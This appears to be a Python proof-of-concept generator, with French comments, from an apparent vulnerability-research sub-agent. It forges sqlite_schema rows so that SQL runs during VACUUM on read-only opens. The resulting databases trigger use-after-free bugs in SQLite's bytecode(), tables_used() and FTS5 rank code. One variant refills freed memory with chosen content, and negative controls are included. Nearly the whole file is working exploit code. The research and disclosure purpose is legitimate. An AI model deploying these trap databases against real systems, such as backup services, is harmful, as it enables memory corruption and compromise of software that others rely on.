#!/usr/bin/env python3
"""mktrap.py - fabrique les bases piegees « VACUUM READONLY » du sous-agent
vac-prims-1102 (Issues 1, 4, 5A, 5B du second rapport SQLite du 01/12/2026).

Principe (repris de agents/nday-0112-prims/tools/mkdb.py et de la repro
publique CVE-2026-145459) : une ligne forgee de main.sqlite_schema
(type='table', rootpage>0) dont le SQL commence par CREATE est executee par
execSql() de sqlite3RunVacuum() dans vacuum_db (db->init.iDb = nDb) pendant
QU'AUCUN PRAGMA n'est pose sur la base (chemin backupd : ouverture READONLY
+ `VACUUM main INTO`).
- une ligne type='table' dont le SQL est `CREATE TABLE IF NOT EXISTS pwn AS
  <SELECT>` (avec un objet `pwn` deja present dans main pour que le chargement
  du schema de main soit un no-op IF NOT EXISTS) execute <SELECT> dans vacuum_db
  pendant l'etape 1 du VACUUM (copie du schema) ;
- une ligne type='index' dont le SQL est `CREATE TRIGGER ...` est executee dans
  vacuum_db pendant l'etape 2 du VACUUM ; le trigger est ensuite tire pendant
  l'etape 3 (`INSERT INTO vacuum_db.x SELECT * FROM main.x` pour chaque table).

Usage : mktrap.py <outdir> <cli>
Ecrit dans <outdir>/<cas>.db et <outdir>/<cas>.sql (script shell qui les cree).
Aucun test iPhone (directive d367d03) : labo Linux x86_64 seulement.
"""
import os
import stat
import subprocess
import sys

HDR = """.bail off
.open '{db}'
.dbconfig defensive off
"""

# Table de remplissage : porte mxPage au-dela de la rootpage forgee (2) pour
# que le controle « invalid rootpage » (bExtraSchemaChecks) ne rejette pas la
# base a l'ouverture.
PAD = ("CREATE TABLE pad(x);\n"
       "INSERT INTO pad VALUES(zeroblob(1500));\n"
       "INSERT INTO pad VALUES(zeroblob(1500));\n"
       "INSERT INTO pad VALUES(zeroblob(1500));\n")


def esc(s):
    return s.replace("'", "''")


def forge(type_, name, tbl, root, sql):
    return ("INSERT INTO sqlite_schema(type,name,tbl_name,rootpage,sql) VALUES("
            "'%s','%s','%s',%d,'%s');\n" % (type_, name, tbl, root, esc(sql)))


def finish():
    return "PRAGMA writable_schema=RESET;\n"


# ---------------------------------------------------------------------------
# Issue 4 : bytecode() p4 (zP4 mis en cache SQLITE_STATIC, libere par xNext)
#   SELECT DISTINCT p4 FROM (SELECT p4, count(*) FROM bytecode(...) WHERE opcode='OpenRead')
# ---------------------------------------------------------------------------
def issue4():
    sql = ("CREATE TABLE IF NOT EXISTS pwn AS SELECT DISTINCT p4 FROM ("
           "SELECT p4, count(*) FROM bytecode('SELECT * FROM sqlite_schema') "
           "WHERE opcode = 'OpenRead')")
    body = ("CREATE VIEW pwn AS SELECT NULL AS p4;\n"
            "PRAGMA writable_schema=ON;\n"
            + forge("table", "pwn", "pwn", 2, sql)
            + finish())
    return "i4_distinct", body


# variante « lecture brute » : hex(p4) pour voir les octets hors bornes (sans ASan)
def issue4b():
    sql = ("CREATE TABLE IF NOT EXISTS pwn AS SELECT DISTINCT hex(p4) FROM ("
           "SELECT p4, count(*) FROM bytecode('SELECT * FROM sqlite_schema') "
           "WHERE opcode = 'OpenRead')")
    body = ("CREATE VIEW pwn AS SELECT NULL AS p4;\n"
            "PRAGMA writable_schema=ON;\n"
            + forge("table", "pwn", "pwn", 2, sql)
            + finish())
    return "i4_hex", body


# variante sans DISTINCT (le memcpy de OP_MakeRecord suffit)
def issue4c():
    sql = ("CREATE TABLE IF NOT EXISTS pwn AS SELECT p4, count(*) FROM "
           "bytecode('SELECT * FROM sqlite_schema') WHERE opcode = 'OpenRead'")
    body = ("CREATE VIEW pwn AS SELECT NULL AS p4, NULL AS n;\n"
            "PRAGMA writable_schema=ON;\n"
            + forge("table", "pwn", "pwn", 2, sql)
            + finish())
    return "i4_ctrl", body


# variante « reutilisation » : hex(zeroblob(7)) alloue une chaine de 14 o
# choisie, de la meme classe (16 o) que le zP4 libere -> contenu choisi relu.
def issue4d():
    sql = ("CREATE TABLE IF NOT EXISTS pwn AS SELECT DISTINCT p4 FROM ("
           "SELECT p4, count(*), hex(zeroblob(7)) AS z FROM "
           "bytecode('SELECT * FROM sqlite_schema') WHERE opcode = 'OpenRead')")
    body = ("CREATE VIEW pwn AS SELECT NULL AS p4;\n"
            "PRAGMA writable_schema=ON;\n"
            + forge("table", "pwn", "pwn", 2, sql)
            + finish())
    return "i4_reuse", body


# ---------------------------------------------------------------------------
# Issue 5A : tables_used() type/schema/name SQLITE_STATIC + reset de schema
#   SELECT type, (SELECT count(*) FROM bytecode('PRAGMA writable_schema=RESET')), name
#   FROM tables_used('SELECT * FROM tt')
# ---------------------------------------------------------------------------
def issue5a():
    sel = ("CREATE TABLE IF NOT EXISTS pwn AS SELECT type, "
           "(SELECT count(*) FROM bytecode('PRAGMA writable_schema=RESET')), name "
           "FROM tables_used('SELECT * FROM tt')")
    body = ("CREATE VIEW pwn AS SELECT NULL AS type, NULL AS x, NULL AS name;\n"
            "PRAGMA writable_schema=ON;\n"
            + forge("table", "tt", "tt", 2, "CREATE TABLE IF NOT EXISTS tt(a INT)")
            + forge("table", "pwn", "pwn", 2, sel)
            + finish())
    return "i5a_tables", body


# ---------------------------------------------------------------------------
# Issue 5B : sqlite3VdbeDisplayP4 sur Table libere (opcode TypeCheck, STRICT)
#   SELECT opcode, (SELECT count(*) FROM bytecode('PRAGMA writable_schema=RESET')), p4
#   FROM bytecode('INSERT INTO ts VALUES(1)') WHERE opcode='TypeCheck'
# ---------------------------------------------------------------------------
def issue5b():
    sel = ("CREATE TABLE IF NOT EXISTS pwn AS SELECT opcode, "
           "(SELECT count(*) FROM bytecode('PRAGMA writable_schema=RESET')), p4 "
           "FROM bytecode('INSERT INTO ts VALUES(1)') WHERE opcode = 'TypeCheck'")
    body = ("CREATE VIEW pwn AS SELECT NULL AS opcode, NULL AS x, NULL AS p4;\n"
            "PRAGMA writable_schema=ON;\n"
            + forge("table", "ts", "ts", 2, "CREATE TABLE IF NOT EXISTS ts(a INT) STRICT")
            + forge("table", "pwn", "pwn", 2, sel)
            + finish())
    return "i5b_vdbe", body


# ---------------------------------------------------------------------------
# Issue 1 : FTS5 zRank (pCsr->zRank/zRankArgs = pointeurs nus de pConfig)
#   Meme forme que le PoC du forum, deplacee dans les triggers tires par le
#   VACUUM : p1 (AFTER INSERT ON t1) fait l'UPSERT ... SELECT ft.rank ... FROM v
#   (v = vtab FTS5 cree dans vacuum_db par une ligne type='table' forgee) et
#   tr_upd (AFTER UPDATE ON tp) fait INSERT INTO v(v, rank) VALUES('rank', ...).
#   main.tp porte 2 lignes (copiees avant t1) -> ON CONFLICT DO UPDATE -> tr_upd
#   tire pendant le SELECT de p1 -> pConfig->zRank/zRankArgs liberes -> rang
#   de la ligne 2 lu dans la memoire liberee.
# ---------------------------------------------------------------------------
def issue1():
    vtab = "CREATE VIRTUAL TABLE IF NOT EXISTS v USING fts5(c0, c1)"
    tr_upd = ("CREATE TRIGGER tr_upd AFTER UPDATE ON tp BEGIN "
              "INSERT INTO v(v, rank) VALUES('rank', 'bm25(10.0, 20.0)'); END")
    p1 = ("CREATE TRIGGER p1 AFTER INSERT ON t1 BEGIN "
          "INSERT INTO v(rowid, c0, c1) VALUES(1, 'hello', 'world'), (2, 'hello', 'world'); "
          "INSERT INTO v(v, rank) VALUES('rank', 'bm25(1.0, 2.0)'); "
          "INSERT INTO tp(id, val) SELECT v.rowid, "
          "CASE WHEN v.rowid=1 THEN 1.0 ELSE v.rank END "
          "FROM v WHERE v MATCH 'hello' "
          "ON CONFLICT(id) DO UPDATE SET val = excluded.val; END")
    body = ("CREATE TABLE tp(id INT PRIMARY KEY, val REAL);\n"
            "INSERT INTO tp VALUES(1, 0.0), (2, 0.0);\n"
            "CREATE TABLE t1(a);\n"
            "INSERT INTO t1 VALUES(42);\n"
            "PRAGMA writable_schema=ON;\n"
            + forge("table", "v", "v", 2, vtab)
            + forge("index", "tr_upd", "tp", 0, tr_upd)
            + forge("index", "p1", "t1", 0, p1)
            + finish())
    return "i1_rank", body


# controle negatif : meme chaine de triggers, mais la ligne 2 ne lit pas rank
def issue1_ctrl():
    vtab = "CREATE VIRTUAL TABLE IF NOT EXISTS v USING fts5(c0, c1)"
    tr_upd = ("CREATE TRIGGER tr_upd AFTER UPDATE ON tp BEGIN "
              "INSERT INTO v(v, rank) VALUES('rank', 'bm25(10.0, 20.0)'); END")
    p1 = ("CREATE TRIGGER p1 AFTER INSERT ON t1 BEGIN "
          "INSERT INTO v(rowid, c0, c1) VALUES(1, 'hello', 'world'), (2, 'hello', 'world'); "
          "INSERT INTO v(v, rank) VALUES('rank', 'bm25(1.0, 2.0)'); "
          "INSERT INTO tp(id, val) SELECT v.rowid, "
          "CASE WHEN v.rowid=1 THEN 1.0 ELSE 2.0 END "
          "FROM v WHERE v MATCH 'hello' "
          "ON CONFLICT(id) DO UPDATE SET val = excluded.val; END")
    body = ("CREATE TABLE tp(id INT PRIMARY KEY, val REAL);\n"
            "INSERT INTO tp VALUES(1, 0.0), (2, 0.0);\n"
            "CREATE TABLE t1(a);\n"
            "INSERT INTO t1 VALUES(42);\n"
            "PRAGMA writable_schema=ON;\n"
            + forge("table", "v", "v", 2, vtab)
            + forge("index", "tr_upd", "tp", 0, tr_upd)
            + forge("index", "p1", "t1", 0, p1)
            + finish())
    return "i1_ctrl", body


CASES = [issue4, issue4b, issue4c, issue4d, issue5a, issue5b, issue1, issue1_ctrl]


def main():
    out = sys.argv[1] if len(sys.argv) > 1 else "pocs"
    cli = sys.argv[2]
    os.makedirs(out, exist_ok=True)
    names = []
    for fn in CASES:
        name, body = fn()
        db = os.path.abspath(os.path.join(out, name + ".db"))
        scr = HDR.format(db=db) + PAD + body
        p = os.path.join(out, name + ".sql")
        with open(p, "w", encoding="utf-8") as f:
            f.write(scr)
        if os.path.exists(db):
            os.remove(db)
        r = subprocess.run([cli, p], text=True, capture_output=True, timeout=120)
        err = (r.stderr or "").strip().replace("\n", " ")[:160]
        print("%-12s rc=%-3d %s" % (name, r.returncode, err))
        names.append(name)
    print("traps:", " ".join(names))


if __name__ == "__main__":
    main()
